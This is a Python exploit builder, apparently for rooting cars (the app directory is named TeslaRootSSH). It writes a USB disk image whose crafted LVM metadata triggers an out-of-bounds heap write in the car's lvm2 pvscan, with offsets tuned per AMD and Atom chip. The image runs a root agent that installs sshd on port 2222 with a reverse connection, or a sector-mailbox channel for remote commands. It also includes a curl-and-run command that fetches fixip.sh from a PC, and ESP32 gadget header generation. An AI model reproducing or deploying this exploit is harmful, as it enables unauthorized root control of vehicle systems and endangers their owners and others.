#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""300.12 (AMD / Atom) car: LVM PV trigger-chain boot disk (B_66030 + LBA 131072 root agent).

This is a separate path from the 200.x REMOVE_CMD last-sector chain (usbdisk.py / make_usb.py):

  200.x  : udev parses E:REMOVE_CMD at the end of the USB drive -> uses curl to fetch fixip.sh from the PC
  300.12 : car udev runs lvm pvscan -> reads the malicious B_66030 PV metadata at LBA 0 of the USB drive
           → runs the /bin/sh loader at LBA 0 -> dd skip=131072 count=16 | setsid /bin/sh
           → the 8192-byte root agent at LBA 131072 -> installs sshd:2222 + revwatch reverse connection

This module only builds the "disk": it writes lvm/B_66030_blob.bin to LBA 0..20 and lvm/ssh_agent.sh
(with REV_HOSTS / REV_PORT replaced per --ips / --port) to LBA 131072; the whole disk is 128 MiB.

**Two 300.12 disk layouts (--agent)**:
  ssh (default) : ssh_agent.sh at LBA 131072; on a hit it installs sshd:2222 + revwatch reverse-connecting to PC:2222
                (requires the computer to be running this project's HTTP 8000 / reverse SSH 2222)
  sector      : rapRabbit's AGENT_SCRIPT at LBA 131072 (lvm/sector_agent.sh, 1777 B) --
                a pure sector mailbox: every 1 second it reads "<id>\n<command>" from LBA 131200 and runs it,
                writes output to LBA 131264 (16 KiB) and status to LBA 131328. **No network needed, no services needed on the computer**;
                plug it into the car for 10 seconds, pull it back to the computer, and read the result (this is the layout verified on a real car in the handoff package).
                Mailbox layout constants: CMD_LBA 131200 / OUT_LBA 131264 (32 sectors) / STAT_LBA 131328 /
                RAN_MARK_LBA 131329 / debug flags 131400..131448.

**AMD / Atom chips**: 300.12 uses the same lvm2 2.03.31 on both, but the AMD (Ryzen) and Intel/Atom
(MCU2) rootfs images are two different builds with different heap layouts, so 4 key
stripe extent values (pe49/pe55/pe59/pe61) in the malicious PV metadata must be tuned per chip, otherwise the out-of-bounds write misses
`cmd->filter` and pvscan exits after reading the metadata (never running the LBA0 loader). With `--chip atom`,
these 4 numbers are patched in place in the stock AMD blob and both LVM2 CRCs are recomputed (see retune_blob).

Writing the whole disk wipes the USB drive (use a dedicated drive). Unlike make_usb.py, which only writes the last 512 bytes.

Subcommands (called by the app, output JSON):
  --build [--chip amd|atom] [--agent ssh|sector] [--cmd "..."] [--ips "a b"] [--port 2222] [--out F]
                                                                   build a 128 MiB image (default agent=ssh)
  --device DEV [...] --yes                                          write the whole disk to DEV (needs root)
  --inspect DEV                                                     read-only inspection: blob chip / agent type / hit criteria / mailbox output
  --send-cmd "CMD" [--id N] DEV                                     write one command to the sector mailbox at LBA 131200 (needs root)
"""
import argparse
import hashlib
import json
import os
import pathlib
import re
import struct
import sys
import zlib

HERE = pathlib.Path(__file__).resolve().parent
if str(HERE) not in sys.path:
    sys.path.insert(0, str(HERE))

import sshkey  # noqa: E402

LVM_DIR = HERE / "lvm"
BLOB = LVM_DIR / "B_66030_blob.bin"
AGENT_TPL = LVM_DIR / "ssh_agent.sh"
SECTOR_AGENT = LVM_DIR / "sector_agent.sh"   # rapRabbit AGENT_SCRIPT (sector mailbox, 1777 B)
SECTOR_AGENT_BYTES = 1777

IMG_SIZE = 128 * 1024 * 1024          # 128 MiB (262144 x 512B)
SECTOR = 512
AGENT_LBA = 131072                     # at 64 MiB; loader dd skip=131072 count=16
AGENT_BYTES = 8192                     # 16 sectors
RAN_MARK_LBA = 131329                  # loader printf L | dd seek=131329 writes here
RAN_MARK = 0x4C                        # 'L' = loader ran (= out-of-bounds write hit)

# -- Sector mailbox (--agent sector, layout verified on a real car in the handoff package; AGENT_SCRIPT constants) --
CMD_LBA = 131200                       # "<id>\n<command>" (space-padded to 512 B, command <= 510 B)
OUT_LBA = 131264                       # output area, 32 sectors = 16 KiB
OUT_SECTORS = 32
STAT_LBA = 131328                      # "<id> <rc>"
AGENT_FLAG_LBAs = (131400, 131408, 131416, 131424, 131432, 131440, 131448)  # X A 1 2 3 4 5
AGENT_DEFAULT_CMD = "id; uname -a"
AGENT_CHOICES = ("ssh", "sector")
BLOB_BYTES = 10752                     # LBA 0..20 (LBA0 loader + LVM metadata)
BLOB_SHA256 = "2c04da1726c033708702cd8fe850fc7c1171e9297fbb23ef117185b49777122c"  # stock AMD blob

# -- Chips and pe tuning (the 4 extent values in the stripes array in the LVM2 metadata) --
# The exploit's out-of-bounds write lands stripes entries in the neighbouring heap object around cmd_context; the 4 special values are the
# "controlled data": pe49 encodes the cmd->filter offset (F = pe49 + 0x229: AMD B layout pe49=0x65e07 -> F=0x66030;
# the F-0x230 in early notes was a typo),
# pe55/pe59/pe61 correspond to positions near archive_params / backup_params.
# Atom (Intel MCU2 / Linux ice 5.4.302-PLK) verified on a real car (300.12 Atom handoff package, pe49=0x69c77+0x1a0=0x69e17=433687):
#   F = pe49 + 0x229 = 0x6a040, pe61=0xfe3cb29=266586921; pe55/pe59 are the same as the AMD B layout.
#   pe61 is 24248 larger than AMD B (not a multiple of 16), so it is an independent degree of freedom and cannot be extrapolated with AMD's (F, A/B shift) two-axis model.
MDA_OFFSET = 4096                      # offset of mda_header in the blob (LBA 8)
MDA_HDR_BYTES = 512
PE59_SLOTS = (49, 55, 59, 61)          # the 4 key indices in the stripes array
PE_AMD = (417287, 268362996, 268132868, 266562673)
PE_ATOM = (433687, 268362996, 268132868, 266586921)
CHIP_AMD = "amd"
CHIP_ATOM = "atom"
CHIPS = (CHIP_AMD, CHIP_ATOM)
CHIP_LABEL = {CHIP_AMD: "AMD (Ryzen)", CHIP_ATOM: "Atom (Intel)"}


def _lvm_crc(data):
    """LVM2 crc32: initial value 0xf597a6cf, inverted at the end (equivalent to zlib crc32 with both the initial and final values inverted)."""
    return zlib.crc32(data, 0xF597A6CF ^ 0xFFFFFFFF) ^ 0xFFFFFFFF


def _vg_text_span(blob):
    """The VG metadata text pointed to by mda_header.raw_locn[0], as (start, length)."""
    off, size = struct.unpack_from("<QQ", blob, MDA_OFFSET + 40)
    if not off or not size:
        raise ValueError("blob raw_locn[0] is empty (offset=%d size=%d)" % (off, size))
    return MDA_OFFSET + int(off), int(size)


def retune_blob(base, pe):
    """Replace the 4 stripe extents in the stock AMD blob with pe (4 numbers) and recompute both CRCs.

    Only those 4 decimal numbers in the VG metadata text and the two mda_header checksums (raw_locn[0].crc
    and mda_header's own crc) change; all other bytes (including the LBA0 loader) are kept as-is.
    Each new value must have the same number of decimal digits as the original (the text is replaced in place, with no length change).
    """
    pe = tuple(int(x) for x in pe)
    if len(pe) != len(PE59_SLOTS):
        raise ValueError("pe needs %d numbers, got %d" % (len(PE59_SLOTS), len(pe)))
    b = bytearray(base)
    t0, tlen = _vg_text_span(b)
    text = bytes(b[t0:t0 + tlen]).decode("latin1")
    i = text.index("stripes = [")
    j = text.index("]", i)
    ents = list(re.finditer(r'"(pv\d+)",\s*(\d+)', text[i:j]))
    if len(ents) <= max(PE59_SLOTS):
        raise ValueError("stripes has only %d entries, cannot fit pe slots %s"
                         % (len(ents), list(PE59_SLOTS)))
    cur = tuple(int(ents[k].group(2)) for k in PE59_SLOTS)
    if cur != PE_AMD:
        raise ValueError("blob pe values %s are not the expected stock AMD values %s" % (cur, PE_AMD))
    out, last = [], 0
    for k, val in zip(PE59_SLOTS, pe):
        m = ents[k]
        s = str(val)
        if len(s) != len(m.group(2)):
            raise ValueError("pe%d new value %s has a different digit count than the original %s (text is replaced in place)"
                             % (k, s, m.group(2)))
        a = i + m.start(2)
        out.append(text[last:a]); out.append(s)
        last = a + len(m.group(2))
    out.append(text[last:])
    new_text = "".join(out).encode("latin1")
    if len(new_text) != tlen:
        raise ValueError("VG text length changed after editing (%d != %d)" % (len(new_text), tlen))
    b[t0:t0 + tlen] = new_text
    struct.pack_into("<I", b, MDA_OFFSET + 56, _lvm_crc(new_text))
    struct.pack_into("<I", b, MDA_OFFSET, _lvm_crc(bytes(b[MDA_OFFSET + 4:MDA_OFFSET + MDA_HDR_BYTES])))
    return bytes(b)


_ATOM_CACHE = {}


def blob_for_chip(chip=CHIP_AMD):
    """Return the 10752-byte blob for this chip: amd = stock file; atom = pe retuned in place with CRCs recomputed."""
    if chip not in CHIPS:
        raise ValueError("unknown chip %r (choices: %s)" % (chip, "/".join(CHIPS)))
    base = load_blob()
    if chip == CHIP_AMD:
        return base
    if chip not in _ATOM_CACHE:
        _ATOM_CACHE[chip] = retune_blob(base, PE_ATOM)
    return _ATOM_CACHE[chip]


def blob_sha256(chip=CHIP_AMD):
    return hashlib.sha256(blob_for_chip(chip)).hexdigest()


def chip_of_blob(blob):
    """Identify which chip a blob belongs to by sha256; return "" if neither matches."""
    h = hashlib.sha256(blob).hexdigest()
    for c in CHIPS:
        try:
            if h == blob_sha256(c):
                return c
        except Exception:  # noqa: BLE001
            pass
    return ""


ESP32_HDR = "usb_blob_%s.h"             # blob header filename for the ESP32 gadget sketch
ESP32_LEN = "USB_BLOB_%s_LEN"


def esp32_header(chip=CHIP_AMD):
    """C header for the ESP32 gadget: array + length macro (the two copies under esp32/lvm_gadget/; do not hand-edit)."""
    b = blob_for_chip(chip)
    macro = ESP32_LEN % chip.upper()
    out = ["// Auto-generated by `lvm_usb.py --emit-esp32-headers` — do not edit.",
           "// chip=%s  bytes=%d  blob sha256=%s" % (chip, len(b), hashlib.sha256(b).hexdigest()),
           "#pragma once",
           "#include <stdint.h>",
           "#define %s %du" % (macro, len(b)),
           "static const uint8_t usb_blob_%s[%s] = {" % (chip, macro)]
    for i in range(0, len(b), 16):
        out.append("  " + ", ".join("0x%02x" % x for x in b[i:i + 16]) + ",")
    out.append("};")
    return "\n".join(out) + "\n"


def cmd_emit_esp32_headers(outdir):
    os.makedirs(outdir, exist_ok=True)
    files = {}
    for chip in CHIPS:
        p = os.path.join(outdir, ESP32_HDR % chip)
        with open(p, "w", encoding="utf-8", newline="\n") as f:
            f.write(esp32_header(chip))
        files[chip] = p
    _json({"ok": True, "dir": outdir, "files": files,
           "sha256": {c: blob_sha256(c) for c in CHIPS}})
    return 0


def appdata_dir():
    """The app's private directory (mac: ~/Library/Application Support/TeslaRootSSH; win: %APPDATA%\\TeslaRootSSH)."""
    if os.name == "nt":
        base = os.environ.get("APPDATA") or os.path.expanduser("~")
        return os.path.join(base, "TeslaRootSSH")
    return os.path.expanduser("~/Library/Application Support/TeslaRootSSH")


def load_blob():
    b = BLOB.read_bytes()
    if len(b) != BLOB_BYTES or hashlib.sha256(b).hexdigest() != BLOB_SHA256:
        raise ValueError("lvm/B_66030_blob.bin verification failed (length %d, expected %d / sha %s)"
                         % (len(b), BLOB_BYTES, BLOB_SHA256[:16]))
    return b


def render_agent(hosts, port):
    """Replace the REV_HOSTS / REV_PORT / key placeholders in the ssh_agent.sh template with real values.
    Keys come from the local sshkey (generated on first run); the repo only holds placeholders.
    The loader reads only 16 sectors (8192 bytes): if the agent is too long, IPs are dropped from the end of REV_HOSTS until it fits."""
    txt = AGENT_TPL.read_text(encoding="utf-8")
    txt = (txt.replace("__AUTHORIZED_KEY__", sshkey.pubkey("id_tesla"))
              .replace("__ID_REV_PRIV__", sshkey.privkey("id_rev")))
    hs = (hosts or "").split()
    if any(not re.fullmatch(r"[A-Za-z0-9 .:_-]*", h) for h in hs):
        raise ValueError("--ips contains illegal characters: %r" % hosts)
    if len(txt.encode("utf-8")) > AGENT_BYTES:
        raise ValueError("ssh_agent.sh template alone already exceeds 8192 bytes (%d) -- the loader reads only 16 sectors"
                         % len(txt.encode("utf-8")))
    while True:
        cur = " ".join(hs)
        out = re.sub(r'(?m)^REV_HOSTS="[^"]*"$', 'REV_HOSTS="%s"' % cur, txt, count=1)
        if 'REV_HOSTS="%s"' % cur not in out:
            raise ValueError("REV_HOSTS line not found in ssh_agent.sh")
        if port is not None:
            if not (1 <= int(port) <= 65535):
                raise ValueError("--port is invalid: %r" % port)
            out = re.sub(r'(?m)^REV_PORT="[^"]*"$', 'REV_PORT="%d"' % int(port), out, count=1)
        agent = out.encode("ascii")
        if len(agent) <= AGENT_BYTES:
            return agent
        if not hs:
            raise ValueError("root agent exceeds 8192 bytes (%d) -- the loader reads only 16 sectors" % len(agent))
        hs = hs[:-1]


def load_sector_agent():
    """Sector-mailbox AGENT_SCRIPT (lvm/sector_agent.sh, = rapRabbit AGENT_SCRIPT, 1777 B).
    Byte-identical to the copy embedded in the ESP32 gadget sketch (locked by tests)."""
    b = SECTOR_AGENT.read_bytes()
    if len(b) != SECTOR_AGENT_BYTES:
        raise ValueError("lvm/sector_agent.sh length %d, expected %d" % (len(b), SECTOR_AGENT_BYTES))
    if not b.startswith(b"#!/bin/sh"):
        raise ValueError("lvm/sector_agent.sh is not a shell script")
    return b


def trigger_cmd(ips, limit=SECTOR - 2):
    """Pre-seeded sector-mailbox command: fetch fixip.sh from the PC and run it (installs sshd:2222 + revwatch reverse connection).
    Same "content" as make_usb.trigger_cmd, but without the /bin/sh -c '...' wrapper -- the agent itself runs
    `/bin/sh -c "$cmd"`. If there are too many IPs and it exceeds 510 B, IPs are dropped from the end."""
    hs = [x for x in (ips or []) if x]
    if not hs:
        raise ValueError("trigger_cmd needs at least 1 PC IP")
    while True:
        c = ("for H in %s; do curl -fsS -m 3 -o /home/tesla/fixip.sh http://$H:8000/fixip.sh && break; "
             "done; chmod 755 /home/tesla/fixip.sh && sh /home/tesla/fixip.sh" % " ".join(hs))
        if len(c.encode("utf-8")) <= limit:
            return c
        if not hs:
            raise ValueError("trigger command exceeds %d B" % limit)
        hs = hs[:-1]


def _put_cmd(raw, cmd, cid=1):
    """Write "<id>\n<command>" into LBA 131200 (space-padded to 512 B, matching ESP32 handleCmd)."""
    payload = (str(int(cid)) + "\n" + cmd).encode("utf-8")
    if len(payload) > SECTOR - 2:
        raise ValueError("command too long (%d B, limit 510 B; the agent reads only one 512B sector)" % len(payload))
    off = CMD_LBA * SECTOR
    raw[off:off + SECTOR] = payload + b" " * (SECTOR - len(payload))


def build_sector_image(hosts="", port=2222, chip=CHIP_AMD, cmd=AGENT_DEFAULT_CMD, cid=1):
    """Sector-mailbox 300.12 disk layout (sha f699e1e5... verified on a real car in the handoff package, Atom chip):
    LBA 0..20 blob, LBA 131072 AGENT_SCRIPT (16 sectors), LBA 131200 pre-seeded command, everything else zero."""
    blob = blob_for_chip(chip)
    agent = load_sector_agent()
    raw = bytearray(IMG_SIZE)
    raw[:BLOB_BYTES] = blob
    off = AGENT_LBA * SECTOR
    raw[off:off + len(agent)] = agent
    _put_cmd(raw, cmd, cid)
    return bytes(raw), agent


def build_image(hosts="", port=2222, chip=CHIP_AMD, agent="ssh",
                cmd=AGENT_DEFAULT_CMD, cid=1):
    """Return (128 MiB bytes, agent bytes). Blob at LBA0, agent at LBA 131072.

    agent="ssh"    -> lvm/ssh_agent.sh (REV_HOSTS / REV_PORT replaced, reverse-connects to PC:2222)
    agent="sector" -> lvm/sector_agent.sh (sector mailbox, no network needed)
    """
    if agent not in AGENT_CHOICES:
        raise ValueError("unknown agent mode %r (choices: %s)" % (agent, "/".join(AGENT_CHOICES)))
    if agent == "sector":
        return build_sector_image(hosts, port, chip, cmd, cid)
    blob = blob_for_chip(chip)
    ag = render_agent(hosts, port)
    raw = bytearray(IMG_SIZE)
    raw[:BLOB_BYTES] = blob
    off = AGENT_LBA * SECTOR
    raw[off:off + len(ag)] = ag
    return bytes(raw), ag


def agent_kind(agent_bytes):
    """Identify the agent type from the contents at LBA 131072: sector (sector-mailbox AGENT_SCRIPT, contains "skip=131200")
    / ssh (ssh_agent.sh, contains REV_HOSTS=) / ""."""
    b = bytes(agent_bytes)
    if not b.startswith(b"#!/bin/sh"):
        return ""
    if b"skip=131200" in b and b"seek=131264" in b:
        return "sector"
    return "ssh"


def _json(o):
    print(json.dumps(o, ensure_ascii=False))


def cmd_build(ips, port, out, chip=CHIP_AMD, agent="ssh", cmd=AGENT_DEFAULT_CMD, cid=1,
              trigger=False):
    hosts = " ".join(ips or [])
    if agent == "sector" and trigger:
        cmd = trigger_cmd(ips)
    raw, ag = build_image(hosts, port, chip, agent, cmd, cid)
    default_name = ("lvm_sector_%s_usb.img" % chip) if agent == "sector" else "lvm_B_66030_usb.img"
    p = out or os.path.join(appdata_dir(), default_name)
    os.makedirs(os.path.dirname(p), exist_ok=True)
    with open(p, "wb") as f:
        f.write(raw)
    r = {"ok": True, "path": p, "size": len(raw), "sha256": hashlib.sha256(raw).hexdigest(),
         "hosts": hosts, "port": int(port), "agent": agent, "agent_bytes": len(ag),
         "agent_sha256": hashlib.sha256(ag).hexdigest(),
         "chip": chip, "blob_sha256": blob_sha256(chip)}
    if agent == "sector":
        r["cmd"] = cmd
        r["cmd_id"] = int(cid)
    _json(r)
    return 0


def _text(b, limit=None):
    """Sector contents -> readable text (trailing NULs/spaces stripped)."""
    t = b.decode("utf-8", "replace").replace("\x00", " ").rstrip()
    return t[:limit] if limit else t


def cmd_inspect(dev):
    info = _disk_info(dev)
    sectors = info["total_bytes"] // SECTOR
    f = open(info["raw"], "rb")
    try:
        f.seek(0)
        head = f.read(BLOB_BYTES)
        f.seek(AGENT_LBA * SECTOR)
        agent = f.read(AGENT_BYTES)
        # First loader line `printf L | dd seek=131329`: first byte 0x4C = out-of-bounds write hit
        f.seek(RAN_MARK_LBA * SECTOR)
        mark = f.read(SECTOR)
        kind = agent_kind(agent)
        cmd_txt = status_txt = out_txt = ""
        flags = {}
        if kind == "sector":
            f.seek(CMD_LBA * SECTOR)
            cmd_txt = _text(f.read(SECTOR), 512)
            f.seek(STAT_LBA * SECTOR)
            status_txt = _text(f.read(SECTOR), 64)
            f.seek(OUT_LBA * SECTOR)
            out_txt = _text(f.read(OUT_SECTORS * SECTOR), 4096)
            for lba in AGENT_FLAG_LBAs:
                f.seek(lba * SECTOR)
                flags[str(lba)] = _text(f.read(SECTOR), 16)
    finally:
        f.close()
    chip = chip_of_blob(head)
    is_blob = bool(chip)
    hosts = ""
    if agent.startswith(b"#!/bin/sh"):
        m = re.search(rb'(?m)^REV_HOSTS="([^"]*)"$', agent)
        hosts = m.group(1).decode("ascii", "replace") if m else ""
    r = {"ok": True, "device": info["node"], "model": info["model"],
         "size_gb": round(info["total_bytes"] / 1e9, 1), "sectors": sectors,
         "is_lvm_boot": is_blob,
         "chip": chip,
         "agent_mode": kind,
         "has_agent": bool(agent.startswith(b"#!/bin/sh")),
         "ran": bool(mark) and mark[0] == 0x4C,
         "marker_byte": mark[0] if mark else None,
         "hosts": hosts,
         "agent_head": agent[:64].decode("ascii", "replace").split("\n")[0]}
    if kind == "sector":
        r.update({"cmd": cmd_txt, "status": status_txt, "out": out_txt, "flags": flags,
                  "root_confirmed": ("uid=0(root)" in out_txt)})
    _json(r)
    return 0


def _disk_info(dev):
    import usbdisk
    return usbdisk.disk_info(dev)


def cmd_write(dev, ips, port, yes, chip=CHIP_AMD, agent="ssh",
              cmd=AGENT_DEFAULT_CMD, cid=1):
    if not yes:
        _json({"ok": False, "msg": "--yes confirmation required (writing the whole disk will wipe this USB drive)"})
        return 1
    hosts = " ".join(ips or [])
    raw, ag = build_image(hosts, port, chip, agent, cmd, cid)
    try:
        info = _disk_info(dev)
        if info["total_bytes"] < IMG_SIZE:
            _json({"ok": False, "msg": "USB drive is only %.1f MB (< 128 MiB), too small for the LVM image"
                                        % (info["total_bytes"] / 1e6)})
            return 1
        import usbdisk
        um = usbdisk.unmount_volumes(dev)
        if um["after"]:
            _json({"ok": False, "msg": "failed to unmount volumes, still mounted: %s. Eject this USB drive in Finder first"
                                        % ", ".join(um["after"])})
            return 1
        f, used, _ = usbdisk.open_disk_write(info)
        try:
            with f:
                f.seek(0)
                step = 4 * 1024 * 1024
                for i in range(0, len(raw), step):
                    f.write(raw[i:i + step])
                f.flush()
                os.fsync(f.fileno())
        finally:
            pass
        # Read-back verification: blob + agent
        g = open(info["raw"], "rb")
        try:
            g.seek(0)
            hb = g.read(BLOB_BYTES)
            g.seek(AGENT_LBA * SECTOR)
            agb = g.read(len(ag))
        finally:
            g.close()
        if hb != raw[:BLOB_BYTES] or agb != ag:
            _json({"ok": False, "msg": "read-back verification failed (blob=%s / agent=%s)"
                                        % (hb == raw[:BLOB_BYTES], agb == ag)})
            return 1
        r = {"ok": True, "device": info["node"], "path": used, "hosts": hosts,
             "port": int(port), "size": IMG_SIZE, "agent": agent, "agent_bytes": len(ag),
             "chip": chip, "blob_sha256": blob_sha256(chip),
             "unmounted": um["before"]}
        if agent == "sector":
            r["cmd"] = cmd
        _json(r)
        return 0
    except PermissionError as e:
        _json({"ok": False, "msg": "disk write rejected by the kernel: %s" % e})
        return 1
    except Exception as e:  # noqa: BLE001
        _json({"ok": False, "msg": str(e)})
        return 1


def cmd_send_cmd(dev, cmd, cid=None):
    """Write one command to the sector mailbox at LBA 131200 (<id>\n<command>, space-padded to 512B).
    The id must increase (the agent uses its in-memory last to spot new commands); without --id, use the old id read back + 1."""
    try:
        info = _disk_info(dev)
        import usbdisk
        um = usbdisk.unmount_volumes(dev)
        if um["after"]:
            _json({"ok": False, "msg": "failed to unmount volumes, still mounted: %s. Eject this USB drive in Finder first"
                                        % ", ".join(um["after"])})
            return 1
        f, used, _ = usbdisk.open_disk_write(info)
        try:
            with f:
                f.seek(CMD_LBA * SECTOR)
                old = f.read(SECTOR)
                if cid is None:
                    oldid = _text(old).split("\n", 1)[0].strip()
                    cid = (int(oldid) + 1) if oldid.isdigit() else 1
                payload = (str(int(cid)) + "\n" + cmd).encode("utf-8")
                if len(payload) > SECTOR - 2:
                    _json({"ok": False, "msg": "command too long (%d B, limit 510 B)" % len(payload)})
                    return 1
                f.seek(CMD_LBA * SECTOR)
                f.write(payload + b" " * (SECTOR - len(payload)))
                f.flush(); os.fsync(f.fileno())
        finally:
            pass
        g = open(info["raw"], "rb")
        try:
            g.seek(CMD_LBA * SECTOR)
            back = g.read(SECTOR)
        finally:
            g.close()
        okv = back.startswith(payload)
        _json({"ok": bool(okv), "id": int(cid), "cmd": cmd, "device": info["node"],
               "readback": _text(back, 120),
               "msg": "wrote LBA 131200" if okv else "read-back mismatch"})
        return 0 if okv else 1
    except Exception as e:  # noqa: BLE001
        _json({"ok": False, "msg": str(e)})
        return 1


def merge_ips(sel, ips_arg):
    """REV_HOSTS candidates: explicit --ips values first, then IPs of NICs selected via --nics, then private IPs auto-detected by netinfo
    (same merge order as make_fixip.py: the selected one comes first, so revwatch tries it first)."""
    out = []
    for x in (ips_arg or "").split() + (sel or "").split():
        if x and x not in out:
            out.append(x)
    try:
        from netinfo import pc_ips
        for x in pc_ips():
            if x not in out:
                out.append(x)
    except Exception:
        pass
    return out


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--build", action="store_true")
    ap.add_argument("--ips", default="")
    ap.add_argument("--nics", default="")
    ap.add_argument("--port", type=int, default=2222)
    ap.add_argument("--out")
    ap.add_argument("--device")
    ap.add_argument("--inspect")
    ap.add_argument("--emit-esp32-headers", metavar="DIR",
                    help="write both chips' blobs as C headers for the ESP32 gadget sketch (usb_blob_amd.h / usb_blob_atom.h)")
    ap.add_argument("--yes", action="store_true")
    ap.add_argument("--chip", default=CHIP_AMD,
                    help="car chip: amd (Ryzen, default) or atom (Intel MCU2); decides the pe tuning")
    ap.add_argument("--agent", default="ssh", help="300.12 disk-layout agent: ssh (default, reverse-connects to PC) or sector (sector mailbox)")
    ap.add_argument("--cmd", default=AGENT_DEFAULT_CMD, help="command pre-seeded at LBA 131200 with --agent sector")
    ap.add_argument("--id", type=int, default=1, help="id of the pre-seeded command with --agent sector")
    ap.add_argument("--trigger", action="store_true",
                    help="with --agent sector, pre-seed the 'fetch fixip.sh and run it' trigger command (uses --ips / --nics)")
    ap.add_argument("--send-cmd", metavar="CMD", help="write one command to the sector mailbox at LBA 131200 (DEV follows as the positional argument)")
    ap.add_argument("--send-id", type=int, default=None, help="id for --send-cmd (default: old id read back + 1)")
    ap.add_argument("dev_pos", nargs="?", help=argparse.SUPPRESS)
    a = ap.parse_args()
    chip = (a.chip or CHIP_AMD).strip().lower()
    if chip not in CHIPS:
        ap.error("--chip must be one of %s" % " / ".join(CHIPS))
    agent = (a.agent or "ssh").strip().lower()
    if agent not in AGENT_CHOICES:
        ap.error("--agent must be one of %s" % " / ".join(AGENT_CHOICES))
    ips = merge_ips(a.nics, a.ips) if not a.ips else a.ips.split()
    if a.emit_esp32_headers:
        return cmd_emit_esp32_headers(a.emit_esp32_headers)
    if a.send_cmd is not None:
        return cmd_send_cmd(a.dev_pos or "", a.send_cmd, a.send_id)
    if a.build:
        return cmd_build(ips, a.port, a.out, chip, agent, a.cmd, a.id, a.trigger)
    if a.inspect:
        return cmd_inspect(a.inspect)
    if a.device:
        return cmd_write(a.device, ips, a.port, a.yes, chip, agent, a.cmd, a.id)
    ap.print_help()
    return 0


if __name__ == "__main__":
    sys.exit(main())
